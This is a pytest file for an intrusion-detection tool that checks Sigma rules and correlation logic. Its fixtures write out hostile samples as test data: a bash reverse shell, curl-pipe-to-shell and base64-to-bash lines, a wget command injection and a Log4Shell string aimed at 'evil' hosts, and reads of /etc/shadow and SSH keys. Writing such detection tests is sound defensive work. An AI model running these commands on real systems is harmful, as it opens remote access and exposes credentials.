"""Detection content quality, engine contract, and correlation behavior."""
from __future__ import annotations

import datetime
import json
from pathlib import Path

import pytest

from ocelli import mitre, sigma
from ocelli.correlate import Correlator

ROOT = Path(__file__).resolve().parents[1]
SIGMA_DIR = ROOT / "ocelli" / "rules" / "sigma"
CORR_DIR = ROOT / "ocelli" / "rules" / "correlate"


def _rules() -> dict[str, dict]:
    return {r["id"]: r for r in sigma.load_rules(SIGMA_DIR) if r.get("id")}


def _event(event_type: str, data: dict, **extra) -> dict:
    return {"event_type": event_type, "timestamp": "2026-12-04T00:00:00Z",
            "host": "host-1", "data": data, **extra}


def _ts(second: int) -> float:
    return datetime.datetime(2026, 12, 4, 0, 0, second,
                             tzinfo=datetime.timezone.utc).timestamp()


@pytest.mark.parametrize("rule_id,event,expected", [
    ("SIGMA-LNX-CRON-PERSIST",
     _event("fim", {"file": {"path": "/etc/cron.d/backdoor"}},
            change="modified"), True),
    ("SIGMA-LNX-CRON-PERSIST",
     _event("fim", {"file": {"path": "/var/log/syslog"}},
            change="modified"), False),
    ("SIGMA-LNX-SYSTEMD-SERVICE",
     _event("fim", {"file": {"path": "/etc/systemd/system/x.service"}},
            change="added"), True),
    ("SIGMA-LNX-SYSTEMD-GENERATOR",
     _event("fim", {"file": {"path": "/etc/systemd/system-generators/x"}},
            change="added"), True),
    ("SIGMA-LNX-SSH-KEYS",
     _event("fim", {"file": {"path": "/home/a/.ssh/authorized_keys"}},
            change="modified"), True),
    ("SIGMA-LNX-SSH-KEYS",
     _event("fim", {"file": {"path": "/home/a/.ssh/known_hosts"}},
            change="modified"), False),
    ("SIGMA-LNX-LD-PRELOAD",
     _event("fim", {"file": {"path": "/etc/ld.so.preload"}},
            change="added"), True),
    ("SIGMA-LNX-SHELL-PROFILE",
     _event("fim", {"file": {"path": "/home/a/.bashrc"}},
            change="modified"), True),
    ("SIGMA-LNX-RC-LOCAL",
     _event("fim", {"file": {"path": "/etc/rc.local"}},
            change="modified"), True),
    ("SIGMA-LNX-XDG-AUTOSTART",
     _event("fim", {"file": {"path": "/home/a/.config/autostart/x.desktop"}},
            change="added"), True),
    ("SIGMA-LNX-ACCOUNT-FILE",
     _event("fim", {"file": {"path": "/etc/pam.d/sshd"}},
            change="modified"), True),
    ("SIGMA-LNX-REVERSE-SHELL",
     _event("auditd", {"type": "EXECVE", "a0": "bash", "a1": "-c",
                       "a2": "bash -i >& /dev/tcp/203.0.113.9/4444 0>&1"}),
     True),
    ("SIGMA-LNX-REVERSE-SHELL",
     _event("auditd", {"type": "EXECVE", "a0": "bash", "a1": "-c",
                       "a2": "ls -la /tmp"}), False),
    ("SIGMA-LNX-DOWNLOAD-EXEC",
     _event("auditd", {"type": "EXECVE", "a2": "curl http://x/y | sh"}),
     True),
    ("SIGMA-LNX-ENCODED-EXEC",
     _event("auditd", {"type": "EXECVE",
                       "a2": "echo payload | base64 -d | bash"}),
     True),
    ("SIGMA-LNX-LOG-TAMPER",
     _event("syslog", {"message": "history -c"}), True),
    ("SIGMA-LNX-AUDIT-DISABLE",
     _event("syslog", {"message": "systemctl stop auditd"}), True),
    ("SIGMA-LNX-AUDIT-DISABLE",
     _event("syslog", {"message": "systemctl status auditd"}), False),
    ("SIGMA-LNX-FIREWALL-DISABLE",
     _event("syslog", {"message": "iptables -F"}), True),
    ("SIGMA-LNX-KMOD-TMP",
     _event("auditd", {"type": "EXECVE", "a0": "insmod",
                       "a1": "/tmp/rootkit.ko"}), True),
    ("SIGMA-LNX-SETUID-EXEC",
     _event("auditd", {"type": "EXECVE", "a0": "chmod", "a1": "u+s"}),
     True),
    ("SIGMA-LNX-TIMESTOMP",
     _event("auditd", {"type": "EXECVE", "a0": "touch", "a1": "-r"}),
     True),
    ("SIGMA-LNX-SHADOW-ACCESS",
     _event("auditd", {"type": "PATH", "key": "cred_access",
                       "name": "/etc/shadow"}), True),
    ("SIGMA-LNX-PRIVATE-KEY-ACCESS",
     _event("auditd", {"type": "PATH", "key": "cred_access",
                       "name": "/home/a/.ssh/id_rsa"}), True),
    ("SIGMA-LNX-PRIVATE-KEY-ACCESS",
     _event("auditd", {"type": "PATH", "key": "cred_access",
                       "name": "/home/a/.ssh/id_rsa.pub"}), False),
    ("SIGMA-LNX-ACCOUNT-DISCOVERY",
     _event("auditd", {"type": "EXECVE", "a0": "cat",
                       "a1": "/etc/passwd"}), True),
    ("SIGMA-LNX-NET-DISCOVERY",
     _event("syslog", {"message": "nmap -sS 10.0.0.0/24"}), True),
    ("SIGMA-HTTP-PATH-TRAVERSAL",
     _event("http", {"http": {"url": "/../../etc/passwd"}}), True),
    ("SIGMA-HTTP-CMD-INJECTION",
     _event("http", {"http": {"url": "/?x=;wget http://evil/x"}}), True),
    ("SIGMA-HTTP-LOG4SHELL",
     _event("http", {"http": {"url": "/?x=${jndi:ldap://evil/a}"}}), True),
    ("SIGMA-HTTP-WEBSHELL",
     _event("http", {"http": {"method": "POST", "url": "/shell.php"}}), True),
    ("SIGMA-HTTP-WEBSHELL",
     _event("http", {"http": {"method": "GET", "url": "/shell.php"}}), False),
    ("SIGMA-DNS-TXT-TUNNEL",
     _event("dns", {"dns": {"rrtype": "TXT",
                            "query": "a" * 60 + ".example"}}), True),
])
def test_new_sigma_rules_match_positive_and_negative(rule_id, event, expected):
    assert sigma.evaluate(_rules()[rule_id], event) is expected


def test_count_distinct_aggregation_for_password_spray():
    rule = _rules()["SIGMA-SSH-SPRAY-USERS"]
    engine = sigma.AggregationEngine()
    for i in range(5):
        ev = _event("syslog", {"message": "Failed password",
                               "src_ip": "203.0.113.5", "user": f"user{i}"},
                    timestamp=f"2026-12-04T00:00:0{i}Z")
        assert engine.matches(rule, ev, now=_ts(i)) is False
    final = _event("syslog", {"message": "Failed password",
                              "src_ip": "203.0.113.5", "user": "user5"},
                   timestamp="2026-12-04T00:00:05Z")
    assert engine.matches(rule, final, now=_ts(5)) is True


def test_large_upload_aggregation():
    rule = _rules()["SIGMA-FLOW-LARGE-UPLOAD"]
    engine = sigma.AggregationEngine()
    for second, size in ((1, 60_000_000), (2, 60_000_000)):
        ev = _event("flow", {"flow": {"bytes_toserver": size},
                             "src_ip": "203.0.113.5"},
                    timestamp=f"2026-12-04T00:00:0{second}Z")
        result = engine.matches(rule, ev, now=_ts(second))
    assert result is True


def test_correlation_sequences_and_metadata():
    rules = {r["id"]: r for r in Correlator._load_rules_dir(CORR_DIR)}
    assert len(rules) >= 7
    ssh = rules["OCELLI-SSH-SUCCESS-AFTER-FAIL-001"]
    c = Correlator([ssh])
    fail = _event("syslog", {"message": "Failed password for root",
                             "src_ip": "203.0.113.5"},
                  timestamp="2026-12-04T00:00:00Z")
    ok = _event("syslog", {"message": "Accepted password for root",
                           "src_ip": "203.0.113.5"},
                timestamp="2026-12-04T00:00:20Z")
    assert c.evaluate(fail, now=_ts(0)) == []
    assert c.evaluate(fail, now=_ts(2)) == []
    assert c.evaluate(fail, now=_ts(4)) == []
    alerts = c.evaluate(ok, now=_ts(20))
    assert len(alerts) == 1
    alert = alerts[0]
    assert alert["data"]["alert"]["metadata"]["confidence"] == [85]
    assert "attack.t1110" in alert["data"]["ocelli"]["tags"]
    assert {"T1110", "T1078"} <= set(
        alert["data"]["alert"]["metadata"]["mitre_technique_id"])

    web = rules["OCELLI-WEB-PROBE-THEN-SQLI-001"]
    c = Correlator([web])
    probe = _event("http", {"http": {"url": "/.env"},
                            "src_ip": "203.0.113.6"},
                   timestamp="2026-12-04T00:00:00Z")
    sqli = _event("http", {"http": {"url": "/?id=1 union select 1"},
                           "src_ip": "203.0.113.6"},
                  timestamp="2026-12-04T00:00:10Z")
    assert c.evaluate(probe, now=_ts(0)) == []
    assert len(c.evaluate(sqli, now=_ts(10))) == 1


def test_sigma_signature_identity_and_revision_are_stable():
    rule = _rules()["SIGMA-LNX-LD-PRELOAD"]
    event = _event("fim", {"file": {"path": "/etc/ld.so.preload"}},
                   change="added")
    first = sigma.to_alert(rule, event)
    again = sigma.to_alert(rule, event)
    alert = first["data"]["alert"]
    assert alert["signature_id"] == rule["id"]
    assert len(alert["signature_rev"]) == 64
    assert alert["signature_rev"] == again["data"]["alert"]["signature_rev"]
    assert alert["metadata"]["sigma_revision"] == [alert["signature_rev"]]
    assert first["data"]["sigma"]["revision"] == alert["signature_rev"]


def test_sigma_alert_metadata_and_rule_coverage():
    rule = _rules()["SIGMA-LNX-LD-PRELOAD"]
    alert = sigma.to_alert(rule, _event("fim", {
        "file": {"path": "/etc/ld.so.preload"}}, change="added"))
    assert alert["data"]["sigma"]["confidence"] == 90
    assert alert["data"]["alert"]["metadata"]["confidence"] == [90]
    assert alert["data"]["alert"]["metadata"]["references"]
    coverage = mitre.rule_coverage(sigma.load_rules(SIGMA_DIR))
    assert coverage["tagged_rules"] >= 45
    assert coverage["techniques"]
    assert any(t["id"] == "T1053.003" for t in coverage["techniques"])
    assert any(t["rules"] for t in coverage["tactics"] if t["id"] == "TA0003")


def test_all_bundled_rule_ids_are_unique():
    ids = [r.get("id") for r in sigma.load_rules(SIGMA_DIR)]
    assert len(ids) == len(set(ids))


def test_all_new_rules_have_operational_metadata():
    new = [r for rid, r in _rules().items()
           if rid.startswith(("SIGMA-LNX-", "SIGMA-HTTP-PATH",
                              "SIGMA-HTTP-CMD", "SIGMA-HTTP-LOG4",
                              "SIGMA-HTTP-WEBSHELL", "SIGMA-DNS-TXT",
                              "SIGMA-FLOW-LARGE", "SIGMA-SSH-SPRAY"))]
    assert len(new) >= 29
    for rule in new:
        assert rule.get("description")
        assert rule.get("tags")
        assert rule.get("falsepositives")
        assert rule.get("confidence", 0) > 0
        assert rule.get("status") in ("stable", "test", "experimental")


def test_ssh_syslog_extracts_user_and_source_for_spray_detection():
    from ocelli.collectors import _syslog_data
    data = _syslog_data(
        "Dec  4 00:00:00 h sshd[1]: Failed password for invalid user bob "
        "from 203.0.113.5 port 2222 ssh2")
    assert data["user"] == "bob"
    assert data["src_ip"] == "203.0.113.5"
